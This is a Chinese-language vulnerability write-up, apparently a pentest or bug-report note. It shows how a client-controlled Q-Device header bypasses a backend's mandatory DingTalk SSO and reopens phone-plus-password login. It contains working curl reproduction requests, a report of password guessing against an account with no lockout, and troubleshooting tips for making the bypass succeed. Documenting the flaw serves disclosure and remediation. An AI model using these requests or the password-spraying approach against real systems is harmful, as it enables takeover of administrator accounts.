# admin.<domain> 后台「钉钉强制登录」被客户端可控 Q-Device 头绕过

## 漏洞本质
后台登录策略 dingtalk_only=true 由服务端下发（GET /yard/auth/dingtalk/start），前端据此隐藏手机号/口令 tab。
但服务端在 POST /user/token 上按 **客户端可自行设置的请求头 Q-Device** 决定「走后台策略还是走 App/H5 策略」：
desktop-yard → 40002「后台请用钉钉登录」；mobile-shop / app-android → 直接进入手机号+口令校验（50001）。
即强制 SSO 这一认证控制被降级成「客户端自选」，后台账号重新暴露在口令攻击面下。

## 前置条件
1. 目标后台与网关同族：admin.<domain>（SPA 后台）+ api.<domain>（统一网关，/user/token、/yard/auth/dingtalk/start）。
2. GET /yard/auth/dingtalk/start 返回 data.dingtalk_only=true（确认策略当前生效，而不是只有前端文案）。
3. 任意合法 UUID 即可当 Q-Session，无需真实会话或令牌。
4. Q-Page: /login 与前端一致；body 里 method=base64("phone_password")=cGhvbmVfcGFzc3dvcmQ=，
   referrer 取前端固定值（本例 h5:/pages/login/index）。

## 复现（单变量对照，A/B 两组 body 完全相同，只差 Q-Device）
```bash
# ---- 0) 确认钉钉强制模式 ----
curl -sk --noproxy '*' \
  "https://api.<domain>/yard/auth/dingtalk/start?return_to=https%3A%2F%2Fadmin.<domain>%2F" \
  -H 'Q-Device: desktop-yard' \
  -H 'Q-Session: 11111111-2222-4333-8444-555555555555'
# 200 {"ok":true,"code":20000,"message":"操作成功","data":{"dingtalk_only":true,
#      "url":"https://login.dingtalk.com/oauth2/auth?redirect_uri=https%3A%2F%2Fadmin.<domain>%2F..."}}

# ---- 1) 基线：后台设备头 → 钉钉策略拒绝 ----
curl -sk --noproxy '*' -X POST "https://api.<domain>/user/token" \
  -H 'Q-Device: desktop-yard' \
  -H 'Q-Session: 11111111-2222-4333-8444-555555555555' \
  -H 'Q-Page: /login' \
  -H 'Content-Type: application/json' \
  -d '{"method":"cGhvbmVfcGFzc3dvcmQ=","phone":"<PHONE>","password":"abcdef","referrer":"h5:/pages/login/index"}'
# 200 {"ok":false,"code":40002,"message":"后台请用钉钉登录","data":{"error":null}}   ← 无 q-token 响应头

# ---- 2) 绕过：仅改 Q-Device ----
curl -sk --noproxy '*' -X POST "https://api.<domain>/user/token" \
  -H 'Q-Device: mobile-shop' \
  -H 'Q-Session: 11111111-2222-4333-8444-555555555555' \
  -H 'Q-Page: /login' \
  -H 'Content-Type: application/json' \
  -d '{"method":"cGhvbmVfcGFzc3dvcmQ=","phone":"<PHONE>","password":"abcdef","referrer":"h5:/pages/login/index"}'
# 200 {"ok":false,"code":50001,"message":"手机号或密码有误","data":{"error":null}} ← 已进入真实口令校验
# Q-Device: app-android 同样得到 50001
```

## 判据
- **40002 vs 50001 的 code 分叉**是唯一硬判据，文案长度/HTTP 状态码（都是 200）不可用。
- 只有当 A 组确为「钉钉强制」类文案、B 组变为「账号或口令错误」类文案，才说明跨过了策略闸门；
  B 组若仍是 40002，说明该网关还按 Host/Referer/账号状态二次分流，不是本打法。
- 返回体出现 q-token / ok:true → 口令命中，登录成功，直接取后台会话。

## 前端侧佐证（拿不到 API 时用静态证据定根因）
抓后台登录 chunk（本例 login.js 与 statusData.*.js）：
- 页面加载即调 dingtalkStart(location.origin + '/')，用返回的 data.dingtalk_only 决定是否渲染手机 tab；
- axios 拦截器把 Q-Device 固定写死为 'desktop-yard'。
所以浏览器里一定被 40002 拦住，绕过点**只存在于直接调 API 并改设备头**——这也是为什么不能只靠页面点按验证。

## 后端口令面特性（本例实测）
- 绕过后的口令校验**无账号级失败计数**：同一手机号 10 组常见口令（111111/123456/…/Quanzhua@2024），1.2s 间隔，全部 50001，全程无 429、无 Retry-After、无锁定提示。
- 这意味着一旦钉钉闸门被绕过，后台账号等于暴露在无限次口令尝试下；弱口令即接管后台。

## 失败/误判常见原因
1. 直接对着 admin.<domain> 打而不是 api.<domain>：后台是纯 SPA，登录逻辑全在网关，打前台只会拿到 404/静态页。
2. 忘了带 Q-Page 或 referrer：部分实现会回落到别的登录分支，得到无关错误码。
3. 设备头名写错（Q-DEVICE / q-device 大小写、换成 X-Device/Device-Type）：该网关严格按 Q-Device 取值，
   换成别的不生效，会退回 40002 或参数错误。
4. dingtalk_only 只在**服务端下发**时才可信；仅凭登录页不显示手机 tab 就判定强制，可能只是前端旧缓存。
5. 若 B 组返回 40002 而不是 50001，优先怀疑中间网关覆写了 Q-Device（例如反向代理统一改写），此时换直连源站或换移动端域名再试。

## 影响与定性
- 认证控制绕过（Vertical privilege boundary validation / 强制 SSO 策略失效 / auth-validate control）。
- 直接后果：后台账号重新可用手机号+口令登录，且无锁定，可做口令喷洒 → 弱口令即管理员后台接管。
- 若本次未持有有效口令，正确表述是「强制认证控制被绕过、口令攻击面重新开放」，不要写成已接管后台。